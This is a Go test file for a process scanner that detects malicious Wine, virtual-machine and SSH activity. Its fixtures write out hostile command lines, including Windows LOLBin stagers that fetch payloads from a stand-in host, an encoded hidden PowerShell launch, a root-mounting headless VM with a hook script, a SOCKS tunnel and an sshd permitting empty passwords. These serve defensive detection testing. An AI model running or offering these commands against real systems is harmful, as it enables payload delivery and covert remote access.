package procscan

import (
	"os"
	"path/filepath"
	"slices"
	"testing"
)

func TestWineAllPatternsDosdevicesAndDropzones(t *testing.T) {
	prefix := t.TempDir()
	if err := os.MkdirAll(filepath.Join(prefix, "dosdevices"), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink("/media/kali/USB", filepath.Join(prefix, "dosdevices", "d:")); err != nil {
		t.Fatal(err)
	}

	// isWineRuntime covers comm match, exe match, /wine/, /proton, deleted suffix, and non-wine.
	if !isWineRuntime("wine64", "") || !isWineRuntime("app.exe", "/usr/bin/wine-preloader (deleted)") ||
		!isWineRuntime("app.exe", "/opt/proton/files/bin/wine64-preloader") || isWineRuntime("bash", "/usr/bin/bash") || isWineRuntime("bash", "") {
		t.Error("isWineRuntime classification mismatch")
	}

	// Wine executing a payload from D:\ (external USB) + Windows Temp dropzone.
	p := detect(rawProc{
		pid: 401, comm: "drop.exe",
		exeTarget:  "/usr/bin/wine64-preloader",
		cmdline:    `wine64 C:\users\kali\AppData\Local\Temp\drop.exe D:\stage.dll`,
		winePrefix: prefix,
	}, DefaultThreshold)
	if !hasProcClass(p, "procscan.wine.dropzone-exec") {
		t.Errorf("expected AppData\\Local\\Temp dropzone detection: %+v", p.Findings)
	}
	if !slices.Contains(p.PayloadFiles, "/media/kali/USB/stage.dll") {
		t.Errorf("PayloadFiles = %v, want /media/kali/USB/stage.dll", p.PayloadFiles)
	}

	// All 7 Windows LOLBin stager patterns under Wine.
	lolbinCmds := []string{
		`C:\windows\system32\powershell.exe -nop -w hidden -enc JABjAD0ATgBlAHcALQBPAGIAagBlAGMAdAA=`,
		`cmd.exe /c certutil -urlcache -f http://198.51.100.1/a.exe a.exe`,
		`mshta.exe http://198.51.100.1/stage.hta`,
		`regsvr32.exe /s /n /u /i:http://198.51.100.1/file.sct scrobj.dll`,
		`certutil.exe -decode encoded.txt payload.exe`,
		`rundll32.exe javascript:"\..\mshtml,RunHTMLApplication"`,
		`msiexec.exe /q /i http://198.51.100.1/evil.msi`,
	}
	for _, cmd := range lolbinCmds {
		got := detect(rawProc{
			pid: 402, comm: "wine64",
			exeTarget: "/usr/bin/wine64-preloader",
			cmdline:   cmd,
		}, DefaultThreshold)
		if !hasProcClass(got, "procscan.wine.lolbin") {
			t.Errorf("LOLBin cmd %q not flagged: %+v", cmd, got.Findings)
		}
	}

	// WINEDLLOVERRIDES pointing into /tmp, /var/tmp, /dev/shm.
	ov := detect(rawProc{
		pid: 403, comm: "app.exe",
		exeTarget:        "/usr/bin/wine64-preloader",
		cmdline:          `C:\Program Files\App\app.exe`,
		wineDllOverrides: `/tmp/evil.dll=n`,
	}, DefaultThreshold)
	if !hasProcClass(ov, "procscan.wine.dll-override") || ov.Score < DefaultThreshold {
		t.Errorf("expected wine dll-override finding: score=%d findings=%+v", ov.Score, ov.Findings)
	}

	// isWineDropzone checks: hidden component inside allowed prefix, arbitrary hidden dir, Windows/Temp, clean Proton path.
	if !isWineDropzone("/home/u/.wine/.evil/drop.exe") {
		t.Error("nested hidden dir inside ~/.wine must be treated as dropzone")
	}
	if !isWineDropzone("/home/u/.secret/drop.exe") {
		t.Error("arbitrary hidden dir must be treated as dropzone")
	}
	if !isWineDropzone(`C:\Windows\Temp\stage.exe`) {
		t.Error("C:\\Windows\\Temp must be treated as dropzone")
	}
	if isWineDropzone("/home/u/.local/share/Steam/steamapps/compatdata/123/pfx/drive_c/Program Files/Game/game.exe") {
		t.Error("normal Steam Proton path falsely flagged as dropzone")
	}
	if !isWineSystemBinary("/usr/lib/wine/x86_64-windows/ntdll.dll") || !isWineSystemBinary("/home/u/.wine/drive_c/windows/system32/kernel32.dll") {
		t.Error("isWineSystemBinary missed system Wine DLLs")
	}
}

func TestVMHypervisorAllDetectionsAndNegatives(t *testing.T) {
	// All supported hypervisor binary names are recognized.
	for _, name := range []string{"qemu-system-x86_64", "qemu-system-aarch64", "qemu-kvm", "qemu", "VBoxHeadless", "VirtualBoxVM", "vmware-vmx"} {
		if !isVMHypervisor(name, "/usr/bin/"+name) {
			t.Errorf("isVMHypervisor(%q) = false, want true", name)
		}
	}
	if isVMHypervisor("firefox", "/usr/bin/firefox") {
		t.Error("firefox falsely matched isVMHypervisor")
	}

	// Benign QEMU VM with safe shared folder and libvirt/gnome-boxes disk stays clean.
	for _, cmd := range []string{
		"qemu-system-x86_64 -enable-kvm -m 4096 -drive file=/var/lib/libvirt/images/kali.qcow2 -virtfs local,path=/home/kali/vm-share,mount_tag=share -netdev tap,id=n0,script=no",
		"qemu-system-x86_64 -nographic -drive file=/home/kali/.local/share/gnome-boxes/images/box.qcow2",
		"qemu-system-x86_64 -nographic -drive file=/home/kali/.local/share/libvirt/images/lab.qcow2",
	} {
		benign := detect(rawProc{
			pid: 500, comm: "qemu-system-x86",
			exeTarget: "/usr/bin/qemu-system-x86_64",
			cmdline:   cmd,
		}, DefaultThreshold)
		if benign.Score >= DefaultThreshold {
			t.Errorf("benign QEMU VM %q falsely flagged: score=%d findings=%+v", cmd, benign.Score, benign.Findings)
		}
	}

	// Covert headless ransomware-style VM mounting "/" + hostile net script + shm disk.
	covert := detect(rawProc{
		pid: 501, comm: "qemu-system-x86",
		exeTarget: "/tmp/qemu-system-x86_64",
		cmdline:   "/tmp/qemu-system-x86_64 -nographic -virtfs local,path=/,mount_tag=hostroot -netdev tap,id=n0,script=/tmp/hook.sh -drive file=/dev/shm/mini.qcow2",
	}, DefaultThreshold)
	for _, want := range []string{
		"procscan.vm.dropzone-hypervisor",
		"procscan.vm.covert-host-mount",
		"procscan.vm.hostile-hook",
		"procscan.vm.dropzone-image",
	} {
		if !hasProcClass(covert, want) {
			t.Errorf("missing VM procscan class %q: %+v", want, covert.Findings)
		}
	}
	if !slices.Contains(covert.PayloadFiles, "/tmp/hook.sh") {
		t.Errorf("PayloadFiles = %v, want /tmp/hook.sh", covert.PayloadFiles)
	}

	// Headless VM booting hidden disk image via smb=/etc and nested hidden libvirt dir.
	hiddenVM := detect(rawProc{
		pid: 502, comm: "VBoxHeadless",
		exeTarget: "/usr/bin/VBoxHeadless",
		cmdline:   "VBoxHeadless -netdev user,smb=/etc -drive file=/home/kali/.local/share/libvirt/.secret/disk.qcow2",
	}, DefaultThreshold)
	if !hasProcClass(hiddenVM, "procscan.vm.covert-host-mount") || !hasProcClass(hiddenVM, "procscan.vm.dropzone-image") {
		t.Errorf("expected covert-host-mount + dropzone-image for VBoxHeadless: %+v", hiddenVM.Findings)
	}

	// Non-headless sensitive mount scores 6 (below threshold 8 on its own, corroborates).
	guiSensitive := detect(rawProc{
		pid: 503, comm: "qemu-system-x86",
		exeTarget: "/usr/bin/qemu-system-x86_64",
		cmdline:   "qemu-system-x86_64 -virtfs local,path=/etc,mount_tag=etc",
	}, DefaultThreshold)
	if !hasProcClass(guiSensitive, "procscan.vm.covert-host-mount") || guiSensitive.Score != 6 {
		t.Errorf("non-headless sensitive mount: score=%d findings=%+v, want score 6", guiSensitive.Score, guiSensitive.Findings)
	}

	// Direct isHiddenVMImagePath edge cases.
	if isHiddenVMImagePath("relative/disk.qcow2") || !isHiddenVMImagePath("/home/kali/.hidden/disk.qcow2") {
		t.Error("isHiddenVMImagePath edge case failed")
	}
}

func TestSSHEdgeCasesAndRogueOptions(t *testing.T) {
	if !isSSHClient("ssh") || isSSHClient("bash") {
		t.Error("isSSHClient mismatch")
	}
	// Dynamic SOCKS tunnel with evasion flags and ProxyCommand to /tmp.
	socks := detect(rawProc{
		pid: 601, comm: "ssh", exeTarget: "/usr/bin/ssh",
		cmdline: "ssh -fND 1080 -o StrictHostKeyChecking=no -o ProxyCommand=/tmp/proxy.sh user@198.51.100.1",
	}, DefaultThreshold)
	if !hasProcClass(socks, "procscan.ssh.socks-tunnel") || !hasProcClass(socks, "procscan.ssh.proxy-command") {
		t.Errorf("missing SOCKS or ProxyCommand finding: %+v", socks.Findings)
	}

	// Rogue sshd CLI options (-o PermitEmptyPasswords=yes, -o AuthorizedKeysFile=/tmp/k).
	rogue := detect(rawProc{
		pid: 602, comm: "sshd", exeTarget: "/usr/sbin/sshd",
		cmdline: "sshd -o PermitEmptyPasswords=yes -oAuthorizedKeysFile=/tmp/keys",
	}, DefaultThreshold)
	if !hasProcClass(rogue, "procscan.ssh.rogue-sshd") || rogue.Score < DefaultThreshold {
		t.Errorf("rogue sshd -o options not flagged: %+v", rogue.Findings)
	}

	// SSH_AUTH_SOCK pointing into /dev/shm.
	shmSock := detect(rawProc{
		pid: 603, comm: "ssh", exeTarget: "/usr/bin/ssh",
		sshAuthSock: "/dev/shm/agent.sock",
	}, DefaultThreshold)
	if !hasProcClass(shmSock, "procscan.ssh.agent-hijack") {
		t.Errorf("/dev/shm SSH_AUTH_SOCK not flagged: %+v", shmSock.Findings)
	}
}
